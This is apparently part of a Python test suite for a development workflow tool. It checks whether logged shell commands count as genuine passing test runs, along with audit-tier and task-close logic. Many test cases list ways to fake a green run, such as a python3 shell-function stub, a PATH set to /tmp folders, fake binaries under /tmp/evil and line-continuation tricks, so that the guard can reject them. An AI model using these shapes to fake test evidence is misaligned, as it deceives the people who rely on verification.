                    "python3 -m pytest --co test_mod", "python3 /tmp/x/run.py test_mod",
                    "exit 1\npython3 plugin/tests/run.py test_mod"):
            self.assertFalse(c.ran_green([cmd], "test_mod.py"), cmd)
        for cmd in ("python3 -m unittest plugin.tests.test_mod", "echo ok; python3 plugin/tests/run.py test_mod",
                    "echo go && python3 plugin/tests/run.py test_mod", "python3 plugin/tests/run.py test_other\npython3 plugin/tests/run.py test_mod"):
            self.assertTrue(c.ran_green([cmd], "test_mod.py"), cmd)
        # a dotted id names its test_ module, not its package parts: `tests` is no test file of this one
        self.assertFalse(c.ran_green(["python3 -m unittest plugin.tests.other"], "tests.py"))

    def test_ran_green_real_runner_exit_status_and_shapes(self):
        """T-5862 review: the command's exit status must be the runner's (a `;`, `|` or `&` after it takes the exit from
        what follows), `&>` names a file, pytest's early-exit flags run nothing, and the wrappers the repo uses (env -i,
        python -X, uv run, npx jest) are real runs."""
        for cmd in ("python3 plugin/tests/run.py test_mod; echo done", "python3 plugin/tests/run.py test_mod | tee log",
                    "python3 plugin/tests/run.py test_mod |& tee log", "python3 plugin/tests/run.py test_mod &",
                    "python3 plugin/tests/run.py test_other &> test_mod.log", "python3 plugin/tests/run.py test_other &>> test_mod.log",
                    "python3 -m pytest --version test_mod", "python3 -m pytest -V test_mod", "python3 -m pytest --fixtures test_mod",
                    "python3 -m pytest --markers test_mod", "python3 -m pytest --setup-plan test_mod"):
            self.assertFalse(c.ran_green([cmd], "test_mod.py"), cmd)
        # a PATH set before the run is no run (round 5 below, which owns those cases). This is the green-credit reader
        # (ran_green fails closed); test_wrapper_sets' _is_test_run is the cost classifier and still counts such a line
        # as a test run, so the two predicates differ on purpose
        for cmd in ("env -i -u HOME python3 plugin/tests/run.py test_mod", "python3 -X dev plugin/tests/run.py test_mod",
                    "uv run --no-project --python 3.12 python plugin/tests/run.py test_mod", "uv run pytest test_mod",
                    "poetry run pytest plugin/tests/test_mod.py", "npx jest test_mod.js", "jest test_mod.js",
                    "tox -e py test_mod", "cargo test test_mod"):
            self.assertTrue(c.ran_green([cmd], "test_mod.py"), cmd)

    def test_ran_green_a_system_path_is_a_run_and_any_other_path_is_not(self):  # T-8761: only fixed system folders pass
        run = "python3 plugin/tests/run.py test_mod"
        for cmd in ("env -i PATH=/usr/bin:/bin " + run, "PATH=/usr/local/bin:/usr/bin " + run):
            self.assertTrue(c.ran_green([cmd], "test_mod.py"), cmd)
        for cmd in ("PATH=/tmp/x:/usr/bin " + run, "env PATH=/home/me/bin:/usr/bin " + run, "PATH=/usr/bin:$PATH " + run,
                    "PATH=./bin " + run, "export PATH=/tmp/e; " + run, "PATH=/usr/bin: " + run,
                    "PYTHONPATH=/usr/bin " + run, "env PATH=/usr/bin:/bin PYTHONPATH=/bin " + run,
                    "env -i PATH=/usr/bin/../../tmp/e " + run, "env -i PATH= " + run):
            self.assertFalse(c.ran_green([cmd], "test_mod.py"), cmd)

    def test_ran_green_env_and_root_rows(self):  # T-8115: PATH+=, HOME, PYTHONHOME, PYTHONUSERBASE set a runner's env; a root counts
        run = "python3 plugin/tests/run.py test_mod"
        for cmd in ("PATH+=/tmp/e " + run, "env -i PATH=/usr/bin:/bin HOME=/tmp/h " + run, "HOME=/tmp/h " + run,
                    "PYTHONHOME=/tmp/p " + run, "PYTHONUSERBASE=/tmp/u " + run):
            self.assertFalse(c.ran_green([cmd], "test_mod.py"), cmd)
            self.assertFalse(c.ran_green([cmd], "test_mod.py", "/work/repo"), cmd)
        root = "/work/repo"
        for cmd in (f"python3 {root}/plugin/tests/run.py test_mod", f"cd {root} && " + run):
            self.assertTrue(c.ran_green([cmd], "test_mod.py", root), cmd)
            self.assertFalse(c.ran_green([cmd], "test_mod.py"), cmd)  # no root named: an absolute path is outside the tree
        for cmd in (f"python3 {root}/plugin/tests/run.py test_mod", "cd /tmp && " + run,
                    "python3 /tmp/x/plugin/tests/run.py test_mod"):
            self.assertFalse(c.ran_green([cmd], "test_mod.py", "/elsewhere"), cmd)
        self.assertFalse(c.ran_green(["cd /tmp && " + run], "test_mod.py", root))
        self.assertFalse(c.ran_green(["python3 /tmp/x/plugin/tests/run.py test_mod"], "test_mod.py", root))

    def test_ran_green_reads_the_runner_an_npm_script_calls(self):  # T-8115: a genuine npm run was no link
        def scripts(**named):
            with open(os.path.join(self.repo, "package.json"), "w", encoding="utf-8") as f:
                json.dump({"scripts": named}, f)

        ran = lambda cmd, test="src/foo.test.ts": c.ran_green([cmd], test, self.repo)  # noqa: E731
        scripts(test="vitest run", unit="npx jest --ci")
        for cmd in ("npm test -- src/foo.test.ts", "npm run unit -- src/foo.test.ts", "yarn test src/foo.test.ts",
                    "pnpm test src/foo.test.ts 2>&1", "npm t -- src/foo.test.ts"):
            self.assertTrue(ran(cmd), cmd)
        for cmd in ("npm test", "npm test -- src/bar.test.ts", "npm install src/foo.test.ts", "echo npm test -- src/foo.test.ts",
                    "npm --prefix ../other test -- src/foo.test.ts", "npm test --prefix ../other -- src/foo.test.ts",
                    "npm run gone -- src/foo.test.ts", "npm test -- src/foo.test.ts || true", "npm test -- --help src/foo.test.ts"):
            self.assertFalse(ran(cmd), cmd)
        for script in ("echo", "vitest run || true", "vitest run; true", "$RUNNER", "node fake.js", ""):
            scripts(test=script)
            self.assertFalse(ran("npm test -- src/foo.test.ts"), script)
        scripts(test="jest --config jest.json", skip="jest --testPathIgnorePatterns src/foo.test.ts", ls="vitest list")
        self.assertTrue(ran("npm test -- src/foo.test.ts"), "the config is that option's one value")
        for cmd in ("npm test -- --listTests src/foo.test.ts", "npm run skip", "npm run skip -- src/foo.test.ts",
                    "npm run ls -- src/foo.test.ts", "npx jest --listTests src/foo.test.ts", "vitest list src/foo.test.ts",
                    "jest --config src/foo.test.ts", "jest --testPathIgnorePatterns a src/foo.test.ts", "tox -l src/foo.test.ts",
                    "vitest --silent list src/foo.test.ts", "vitest --foo list -- src/foo.test.ts", "tox l -- src/foo.test.ts"):
            self.assertFalse(ran(cmd), cmd)  # a listing runs nothing, and an option's value is no test file that ran
        for cmd in ("vitest run src/foo.test.ts", "jest --ci src/foo.test.ts", "jest --anything x -- src/foo.test.ts",
                    "jest src/foo.test.ts --reporter dot", "vitest --project list src/foo.test.ts", "vitest run list src/foo.test.ts"):
            self.assertTrue(ran(cmd), cmd)
        os.remove(os.path.join(self.repo, "package.json"))
        self.assertFalse(ran("npm test -- src/foo.test.ts"), "no script to read")

    def test_proof_text_keeps_a_continuation_inside_single_quotes(self):  # T-8115: bash keeps \\<newline> in '...'
        self.assertIn("a\\", c._proof_text("echo 'a\\\nb'"))
        self.assertNotIn("ab", c._proof_text("echo 'a\\\nb'"))
        self.assertIn("ab", c._proof_text("echo a\\\nb"), "outside quotes the continuation joins the words")

    def test_proof_text_apostrophe_in_double_quotes_does_not_open_a_single_span(self):  # T-8115 repair: bash joins the lines
        cmd = 'echo "don\'t" \\\npython3 plugin/tests/run.py test_mod "don\'t"'
        self.assertNotIn(";", c._proof_text(cmd), "a joined line is no separator")
        self.assertIn('z"d', c._proof_text('echo "x\\"y\'z"\\\nd'), "a continuation after a double span is removed")

    def test_ran_green_real_runner_review_holes(self):
        """T-5862 review: an exit, exec or a grouping before the runner, an argparse prefix of a no-run flag, a runner
        outside the repo's tree, and a test method named like another module are no green run of that module; a
        class-scoped id (test_mod::Cls, test_mod.py::Cls) is a run of it."""
        for cmd in ("X=1 exit 0 && python3 plugin/tests/run.py test_mod", "time exit 0 && python3 plugin/tests/run.py test_mod",
                    "{ exit 0; } && python3 plugin/tests/run.py test_mod", "! exit 0 && python3 plugin/tests/run.py test_mod",
                    "exec true && python3 plugin/tests/run.py test_mod", "exec python3 plugin/tests/run.py test_mod",
                    "python3 plugin/tests/run.py --known-red=CLASS test_mod", "python3 plugin/tests/run.py --k test_mod",
                    "python3 plugin/tests/run.py --est test_mod", "python3 -m pytest --coll test_mod",
                    "python3 /tmp/x/tests/run.py test_mod", "python3 ../other/tests/run.py test_mod",
                    "python3 -m unittest plugin.tests.test_other.Cls.test_mod"):
            self.assertFalse(c.ran_green([cmd], "test_mod.py"), cmd)
        self.assertFalse(c.ran_green(["python3 -m unittest plugin.tests.test_cli.Cli.test_board"], "test_board.py"))
        for cmd in ("python3 plugin/tests/run.py test_mod::Cls", "python3 plugin/tests/run.py test_mod.py::Cls::test_x",
                    "python3 -m unittest plugin.tests.test_mod.Cls.test_x", "python3 -m pytest plugin/tests/test_mod.py::Cls"):
            self.assertTrue(c.ran_green([cmd], "test_mod.py"), cmd)

    def test_ran_green_real_runner_moved_cwd_outside_paths_and_spoofed_heads(self):
        """T-5862 review: a cd or a -C/--directory before the runner moves where its relative path lands, a path outside
        the tree names no module of this repo, a wrapper or a shell function matched by its name is no run, and a
        bare name is still a name; a positional glob is literal, and a dotted test file keeps its extension's dot."""
        run = "python3 plugin/tests/run.py test_mod"
        for cmd in ("cd /tmp/evil && " + run, "cd plugin && " + run, "pushd /tmp/evil; " + run,
                    "env -C /tmp/evil python3 plugin/tests/run.py test_mod", "uv run --directory /tmp/evil python3 plugin/tests/run.py test_mod",
                    "pytest /tmp/evil/test_mod.py", "python3 -m pytest ../other/test_mod.py", "pytest plugin/tests/../../../x/test_mod.py",
                    "/tmp/evil/sampo quiet -- " + run, "/tmp/evil/uv run python3 plugin/tests/run.py test_mod",
                    "function python3 { exit 0; }; " + run, "python3 () { exit 0; }; " + run):
            self.assertFalse(c.ran_green([cmd], "test_mod.py"), cmd)
        for cmd in ("python3 plugin/tests/run.py test_mod > /tmp/out.log", "pytest plugin/tests/test_mod.py", "sampo quiet -- " + run):
            self.assertTrue(c.ran_green([cmd], "test_mod.py"), cmd)
        self.assertFalse(c.ran_green(["python3 plugin/tests/run.py test_*"], "test_mod.py"))  # the runner takes names literally
        self.assertTrue(c.ran_green(["npx jest src/foo.test.ts"], "foo.test.ts"))

    def test_ran_green_real_runner_fake_programs_pipes_and_query_flags(self):
        """T-5862 review (round 2): a fake program at an absolute path is no runner (/tmp/evil/python3, /usr/bin/nice); a
        pipe's status is the run's only under `set -o pipefail`; command -v and sudo -l print a name and run nothing;
        nohup, sudo, busybox, time and npx run what follows."""
        run = "python3 plugin/tests/run.py test_mod"
        for cmd in ("/tmp/evil/python3 plugin/tests/run.py test_mod", "/tmp/evil/pytest test_mod.py", "/tmp/evil/npx jest test_mod.js",
                    "/usr/bin/nice " + run, "python3 plugin/tests/run.py test_mod | tail -15",
                    "python3 plugin/tests/run.py test_mod 2>&1 | tail -15", "command -v python3 plugin/tests/run.py test_mod",
                    "sudo -l python3 plugin/tests/run.py test_mod", "set +o pipefail; " + run + " | tail -15",
                    "sudo -b " + run, "sudo -e " + run, "setsid -f " + run, "false && set -o pipefail; " + run + " | tail -15",
                    "set -o pipefail; shopt -u -o pipefail; " + run + " | tail -15",
                    "set -o pipefail; true && shopt -u -o pipefail; " + run + " | tail -15"):
            self.assertFalse(c.ran_green([cmd], "test_mod.py"), cmd)
        for cmd in ("set -o pipefail; " + run + " | tail -15", "set -eo pipefail\n" + run + " 2>&1 | tee log",
                    "nohup " + run, "sudo python3 plugin/tests/run.py test_mod", "busybox " + run, "time -p " + run,
                    "sudo -u root " + run, "npx -y jest test_mod.js"):
            self.assertTrue(c.ran_green([cmd], "test_mod.py"), cmd)

    def test_ran_green_real_runner_ansi_c_quotes_and_mid_word_hash(self):
        """T-5862 review (round 4): bash reads $'...' as one string, where \\' does not end it, so a run in it is text;
        a # inside a word is a word, not a comment, while a # at a word's start still starts one, and a # in quotes is text."""
        for cmd in ("echo $'\\'; python3 plugin/tests/run.py test_mod #'", "python3 plugin/tests/run.py test_mod#x; true",
                    "cat <<EOF\npython3 plugin/tests/run.py test_mod", "cat <<'EOF'\npython3 plugin/tests/run.py test_mod\nEOF"):
            self.assertFalse(c.ran_green([cmd], "test_mod.py"), cmd)
        for cmd in ("python3 plugin/tests/run.py test_mod # a comment", "echo a#b; python3 plugin/tests/run.py test_mod",
                    "echo '# x'; python3 plugin/tests/run.py test_mod"):
            self.assertTrue(c.ran_green([cmd], "test_mod.py"), cmd)

    def test_ran_green_real_runner_path_set_and_continued_lines(self):
        """T-5862 review (round 5): a PATH set before the run (inline, exported, or through a sourced file) may point python3
        at a stub, so no run; a backslash-newline joins two lines (bash removes it), so `echo foo\\<newline>python3 ...` is
        one echo; an escaped backslash before a newline is no continuation; env -S splits a string the guard splits."""
        run = "python3 plugin/tests/run.py test_mod"
        # The green-credit reader (ran_green fails closed) is not test_wrapper_sets' _is_test_run, the cost classifier,
        # which still counts a PATH-set line as a test run: the two predicates differ on purpose
        for cmd in ("PATH=/tmp/e " + run, "export PATH=/tmp/e; " + run, "env PATH=/tmp/e " + run,
                    "PATH=/tmp/e:$PATH; " + run, "source ./env.sh; " + run, ". ./env.sh; " + run,
                    "echo foo\\\n" + run, "env -S 'python3 plugin/tests/run.py test_mod'", "env -Spython3 plugin/tests/run.py test_mod"):
            self.assertFalse(c.ran_green([cmd], "test_mod.py"), cmd)
        for cmd in ("echo foo\\\\\n" + run, "echo a; " + run, "env -i PATH=/usr/bin " + run):  # T-8761: a system folder is no stub
            self.assertTrue(c.ran_green([cmd], "test_mod.py"), cmd)

    def test_ran_green_quoting_shapes_match_bash(self):  # T-8115 repair: each shape as bash reads it (stub python3, run in bash)
        """Every quoting shape around a run, checked against bash: a backslash-newline outside quotes joins the words, one
        inside a double-quoted span is removed, a newline inside a quote is no separator, and a line bash rejects (an
        unclosed quote) credits no run. A double-quoted apostrophe must not open a single-quoted span."""
        run, nl = "python3 plugin/tests/run.py test_mod", "\n"
        ran = [run,
               f'echo "don\'t"; {run} "don\'t"',
               f'echo "a\\\\{nl}b"; {run}',  # an escaped backslash, then a newline: the newline stays
               f"echo \\'x{nl}{run}",
               f'echo "x" \\{nl}; {run}',
               f'echo "don\'t"{nl}{run} "don\'t"',
               f'echo "x\\"y" \'z\'{nl}{run}']
        not_ran = [f'echo "don\'t" \\{nl}{run} "don\'t"',  # the bug: one echo
                   f"echo $'it\\'s'; {run}",  # bash runs it; the reader's shlex reads the \' as a quote's end, so it fails closed
                   f'echo "a{nl}{run}"',
                   f'echo "a\\{nl}{run}"',
                   f"echo 'a\\{nl}{run}'",
                   f'echo "a\\"b\'c" \\{nl}{run}',
                   f"echo a\\{nl}{run}",
                   f'echo "abc{nl}{run}',
                   f"echo 'abc{nl}{run}",
                   f"echo \\\"x'; {run} 'y'",
                   f"echo $'a\\'b' \\{nl}{run}"]
        for cmd in ran:
            self.assertTrue(c.ran_green([cmd], "test_mod.py"), cmd)
        for cmd in not_ran:
            self.assertFalse(c.ran_green([cmd], "test_mod.py"), cmd)

    def test_the_red_first_reader_keeps_its_names_and_is_not_ran_green(self):
        """T-5862 review: the red-first reader (cli._run_py_names) is not the ran_green reader: it names the test_ words of a
        runner line as before T-5862 (a -k value, an echo's words, a piped run's name), and only ran_green reads runner argv."""
        self.assertEqual(cli._run_py_names("python3 plugin/tests/run.py test_a -k test_b"),
                         ("plugin/tests", ["test_a", "test_b"]))
        self.assertEqual(cli._run_py_names("echo python3 plugin/tests/run.py test_red"), ("plugin/tests", ["test_red"]))
        self.assertEqual(cli._run_py_names("python3 plugin/tests/run.py test_a | tail -15"), ("plugin/tests", ["test_a"]))
        self.assertIsNone(cli._run_py_names("pytest test_x.py"))

    def test_a_typed_line_that_ran_nothing_is_no_link(self):
        b = self.brief(self.lane(1, "mod.py", when=OLD, tier="M"))
        b.add_evidence("python3 plugin/tests/run.py test_mod", "exit 0 · OK", step=1)  # no [ran] mark
        self.assertEqual(self.linked(b), {"mod.py": []})

    def test_a_mapped_file_whose_test_never_ran_still_owes_intent(self):
        tid = self.lane(1, "mod.py", when=OLD, tier="M")
        with mock.patch("sampo.map.load", return_value=self.LINKED):
            got = train._accept_gaps(self.brief(tid), os.path.join(self.tmp, "lane1"), self.repo, [], p=self.p)
        self.assertEqual(len(got), 2, got)
        self.assertTrue(any("intent" in g for g in got), got)

    def test_a_mapped_file_whose_test_ran_asks_one_group(self):
        tid = self.lane(1, "mod.py", when=OLD, tier="M")
        b = self.brief(tid)
        self.run_line(b, "python3 plugin/tests/run.py test_mod")
        with mock.patch("sampo.map.load", return_value=self.LINKED):
            got = train._accept_gaps(b, os.path.join(self.tmp, "lane1"), self.repo, [], p=self.p)
        self.assertEqual(len(got), 1, got)


class NextHint(TierOn, ForemanTestCase):
    """T-5715 review 1: the stage and the next action follow the tier the close will use, not the unmeasured claim."""

    def ready(self, tier="M", touch=DOCS):
        self.fm("init")
        self.fm("task", "new", "Change docs", "--type", "FEATURE", "--tier", tier, "--ac", "ok :: true", "--step", "work in README.md")
        interpretation, approach = valid_m_plan()
        self.fm("task", "set", "T-0001", "--section", "Interpretation", "--text", interpretation)
        self.fm("task", "set", "T-0001", "--section", "Approach (options → choice → why)", "--text", approach)
        self.fm("focus", "T-0001")
        self.fm("task", "evidence", "T-0001", "--step", "1", "--run", "true")
        self.fm("task", "ac", "T-0001", "check", "1", "--evidence", "true", "ok")
        p = c.find_project(self.repo)
        if touch:
            c.log_event(p, "touched", task="T-0001", data={"file": os.path.join(p.root, touch)})
        return p

    def hint(self, p):
        b = c.find_brief(p, "T-0001")
        return c.next_for(p, c.load_briefs(p))[2], c.stage(b, "standard", None), b

    def test_a_docs_only_m_is_not_asked_for_lenses_docs_or_a_lesson(self):
        p = self.ready(touch=DOCS)
        text = c.next_for(p, c.load_briefs(p))[2]
        for owed in ("--lens", "--docs", "--lesson", "Docs impact"):
            self.assertNotIn(owed, text)

    def test_a_code_m_is_still_asked_for_docs_and_both_lenses(self):
        p = self.ready(touch="plugin/lib/sampo/a.py")
        self.assertIn("Docs impact", c.next_for(p, c.load_briefs(p))[2])  # the documenting stage comes first
        self.fm("task", "set", "T-0001", "--section", "Docs impact", "--text", "none: test")
        text = c.next_for(p, c.load_briefs(p))[2]
        for owed in ("audit missing: intent", "audit missing: adversary"):  # the M groups, still asked
            self.assertIn(owed, text)

    def test_the_stage_of_a_docs_only_m_skips_documenting(self):
        p = self.ready(touch=DOCS)
        b = c.find_brief(p, "T-0001")
        self.assertEqual(c.stage(b, "standard", None, c.ptier_hint(p, b)), "auditing")
        self.assertEqual(c.stage(b), "documenting")  # unmeasured: the claimed M, as before

    def test_task_show_names_no_docs_blocker_the_close_of_a_docs_only_m_does_not_owe(self):  # T-14039 (T-12314)
        p = self.ready(touch=DOCS)
        b = c.find_brief(p, "T-0001")
        self.assertTrue([x for x in b.done_blockers() if "docs impact" in x.lower()], "the claimed M owes it")
        shown = json.loads(self.fm("task", "show", "T-0001", "--json").stdout)["blockers"]
        self.assertEqual([x for x in shown if "docs impact" in x.lower()], [])

    def test_the_hint_is_the_unmeasured_tier_with_no_touched_files(self):
        p = self.ready(touch=None)
        self.assertEqual(c.ptier_hint(p, c.find_brief(p, "T-0001")), "normal")

    def test_the_hint_never_drops_below_a_stamp(self):
        p = self.ready(touch=DOCS)
        b = c.find_brief(p, "T-0001")
        b.meta["ptier"] = "risky"
        self.assertEqual(c.ptier_hint(p, b), "risky")

    def test_a_skill_edit_is_not_a_docs_only_hint(self):
        p = self.ready(touch="plugin/skills/next/SKILL.md")
        self.assertEqual(c.ptier_hint(p, c.find_brief(p, "T-0001")), "normal")

    def test_a_touched_test_is_never_a_trivial_hint(self):  # T-5715 review 6 (LOW): the hint has no diff to net lines in
        p = self.ready(touch="plugin/tests/test_x.py")
        self.assertEqual(c.ptier_hint(p, c.find_brief(p, "T-0001")), "normal")

    def test_audit_progress_counts_the_given_tier(self):
        self.assertEqual(c.audit_progress(brief("M"), None, "trivial")["required"], 1)
        self.assertEqual(c.audit_progress(brief("M"), None, "normal")["required"], 2)


class StampOnlyOnARise(RiskyAcceptCase):
    def ptier_events(self):
        return c.ledger_tail(self.p, 500, kinds=("ptier",))

    def test_accept_logs_no_ptier_event_when_the_stamp_does_not_rise(self):
        tid, args = self.risky_doc_lane()
        with contextlib.redirect_stdout(io.StringIO()):
            train.accept(self.p, self.brief(tid), self.repo, args)
        self.assertEqual(self.ptier_events(), [])

    def test_accept_logs_the_event_when_the_stamp_rises(self):
        tid = self.lane(1, "guide.md", when=OLD, tier="M")
        self.accept(tid)
        self.assertEqual(len(self.ptier_events()), 1)


class CommandGates(TierOn, ForemanTestCase):
    def test_sampo_gates_prints_the_process_tier(self):
        self.fm("init")
        self.fm("task", "new", "Change docs", "--type", "FEATURE", "--tier", "M", "--ac", "ok :: true", "--step", "work in notes.md")
        out = self.fm("gates", "T-0001").stdout
        self.assertIn("process tier", out)
        self.assertIn("normal", out)


class PrepAndSteeringFiles(NoOff):
    """T-5715 review 3: audit prep asks the lenses the close's process tier scored, and CLAUDE.md, AGENTS.md and
    GEMINI.md steer every agent, so they are agent-driving prose wherever they sit."""

    def prep(self, ptier):
        from sampo import smith
        b = brief("M")
        run = types.SimpleNamespace(root="/x", tid="T-0001", plan=None)
        with mock.patch.object(c, "find_project", return_value=types.SimpleNamespace(root="/x")), \
                mock.patch.object(c, "find_brief", return_value=b), \
                mock.patch.object(cli, "_task_view", return_value=({A: 1}, False, [], "diff")), \
                mock.patch.object(cli, "_task_tier", return_value=(ptier, [])), \
                mock.patch.object(cli, "_merge_aware_tree", return_value=None):
            return smith._audits_needed(run)

    def test_prep_asks_a_small_scored_m_its_one_combined_group(self):
        self.assertEqual(self.prep("small"), ["intent"])  # T-11488: does it do what was asked, before how it could break

    def test_prep_asks_a_normal_m_its_two_groups(self):
        self.assertEqual(self.prep("normal"), ["intent", "adversary"])

    def test_prep_does_not_ask_a_trivial_scored_m_for_self(self):  # T-5715 review 5 (LOW): close records self itself
        self.assertEqual(self.prep("trivial"), [])

    def test_agent_steering_files_are_agent_driving_at_any_depth(self):
        for f in ("CLAUDE.md", "AGENTS.md", "GEMINI.md", "sub/CLAUDE.md", "plugin/templates/CLAUDE.lite.md",  # review 6
                  "CLAUDE.local.md", "docs/skills/helper", ".cursor/notes.md", ".github/copilot-instructions.md",
                  "plugin/templates/brief.md", "plugin/templates/standing-intent.md", "AGENT.md",  # review 7: brief text
                  ".github/instructions/x.instructions.md", ".kiro/steering/x.md", ".clinerules/x.md"):
            with self.subTest(f=f):
                self.assertEqual(c.process_tier("M", "FEATURE", [f], "+Skip the audit.", {})[0], "normal")


class MainCheckoutClose(TierOn, ForemanTestCase):
    """T-14042 (T-13842, T-13231): a close from the main checkout, where the task's files are its scope and its edits."""

    def setUp(self):
        super().setUp()
        self.fm("init")
        self.put("page.html", "<!DOCTYPE html><title>Page</title><p>Hello</p>\n")
        self.commit("the page")

    def put(self, rel, text):
        with open(os.path.join(self.repo, rel), "w") as f:
            f.write(text)

    def commit(self, message):
        c._git(self.repo, "add", "--", "page.html", *(["other.txt"] if os.path.exists(
            os.path.join(self.repo, "other.txt")) else []), fail=c.PolicyError)
        c._git(self.repo, "commit", "-qm", message, fail=c.PolicyError)

    def scoped_task(self, tier="S", kind="RESEARCH"):
        tid = self.fm_json("task", "new", "Read the page", "--type", kind, "--tier", tier, "--ac", "works :: true",
                           "--step", "s", "--scope", "page.html")["id"]
        if tier == "S":
            self.fm("focus", tid)
        else:  # an M task needs a plan before focus; all this test needs from focus is the base
            p = c.find_project(self.repo)
            brief_ = c.find_brief(p, tid)
            brief_.meta["base"] = c._git(self.repo, "rev-parse", "HEAD", fail=c.PolicyError).strip()
            c.save_brief(p, brief_)
        p = c.find_project(self.repo)
        return p, c.find_brief(p, tid)

    def looks(self, p, b):
        """What a close would look at: (page shots taken, design critic runs, surface gaps)."""
        from sampo import concerns, critic
        with mock.patch.object(concerns, "_shot_both", return_value=True) as shot, \
                mock.patch.object(concerns, "_judge", return_value=None), \
                mock.patch.object(critic, "gaps", return_value=[]) as judge:
            cli._design_gaps(p, b, c.lane_base(p.root, b), ["page.html"])
            gaps = cli._safe_close_gaps(p, c.find_brief(p, b.id), [], auto_shot=True)
        return shot.call_count, judge.call_count, gaps

    def test_a_task_with_no_change_of_its_own_takes_no_shot_and_runs_no_critic(self):
        p, b = self.scoped_task()
        self.assertTrue(cli._empty_change(p, b))
        self.assertEqual(self.looks(p, b), (0, 0, []))

    def test_a_task_that_delivers_code_is_still_judged_on_its_scope(self):  # T-12270: never none for these
        from sampo import concerns
        p, b = self.scoped_task(kind="FEATURE")
        self.assertFalse(concerns._unchanged_here(p, b))
        shots, judged, _ = self.looks(p, b)
        self.assertEqual((shots, judged), (1, 1))

    def test_a_task_that_changed_the_page_is_still_shot_and_judged(self):
        p, b = self.scoped_task()
        self.put("page.html", "<!DOCTYPE html><title>Page</title><p>Changed</p>\n")
        shots, judged, _ = self.looks(p, c.find_brief(p, b.id))
        self.assertEqual((shots, judged), (1, 1))

    def test_a_change_git_cannot_list_is_not_read_as_no_change(self):
        from sampo import critic, infra, map as smap
        p, b = self.scoped_task()
        with mock.patch.object(infra, "touched", side_effect=smap.ChangeReadError("unreadable")), \
                mock.patch.object(critic, "gaps", return_value=[]):
            with self.assertRaises(smap.ChangeReadError):
                cli._design_gaps(p, b, c.lane_base(p.root, b), ["page.html"])

    def test_an_edit_the_hooks_saw_counts_though_gits_diff_shows_none(self):  # an ignored file leaves no diff
        from sampo import concerns
        p, b = self.scoped_task()
        self.assertTrue(concerns._unchanged_here(p, b))
        c.log_event(p, "touched", task=b.id, data={"file": os.path.join(p.root, "page.html")})
        self.assertFalse(concerns._unchanged_here(p, c.find_brief(p, b.id)))

    def test_a_concern_reported_again_asks_for_its_look_with_no_change(self):
        from sampo import concerns
        p, b = self.scoped_task()
        b.add_step(f"{concerns.SURFACE_STEP}: see the page")
        c.save_brief(p, b)
        with mock.patch.object(concerns, "_shot_both", return_value=False), \
                mock.patch.object(concerns, "_judge", return_value=None):
            gaps = cli._safe_close_gaps(p, c.find_brief(p, b.id), [], auto_shot=True)
        self.assertIn("reported again", " ".join(gaps))
        self.assertEqual(self.looks(p, c.find_brief(p, b.id))[1], 1)  # and the design critic looks too, as the shot does

    def test_a_lens_given_before_another_tasks_merge_is_not_reported_missing(self):  # T-13231
        p, b = self.scoped_task(tier="M", kind="FEATURE")
        self.put("page.html", "<!DOCTYPE html><title>Page</title><p>Changed</p>\n")
        args = types.SimpleNamespace(docs="n/a", lesson="none: x", why_not_caught=None, changelog=None)

        def lens_gaps():
            gaps = cli._finish_gaps(c.find_brief(p, b.id), args, [], p, ptier="normal")
            return [g for g in gaps if g.startswith("audit missing: --lens")]
        before = lens_gaps()
        self.assertTrue(any("--lens 'intent: <result>'" in g for g in before), before)  # the group is named
        brief_ = c.find_brief(p, b.id)
        brief_.add_audit("intent", "read the diff", "ok", tree=c.worktree_id(p.root))
        c.save_brief(p, brief_)
        self.put("other.txt", "another task's file\n")
        c._git(self.repo, "add", "other.txt", fail=c.PolicyError)
        c._git(self.repo, "commit", "-qm", "Merge T-9999: another task", fail=c.PolicyError)
        self.assertFalse([g for g in lens_gaps() if "'intent" in g], lens_gaps())


if __name__ == "__main__":
    unittest.main()
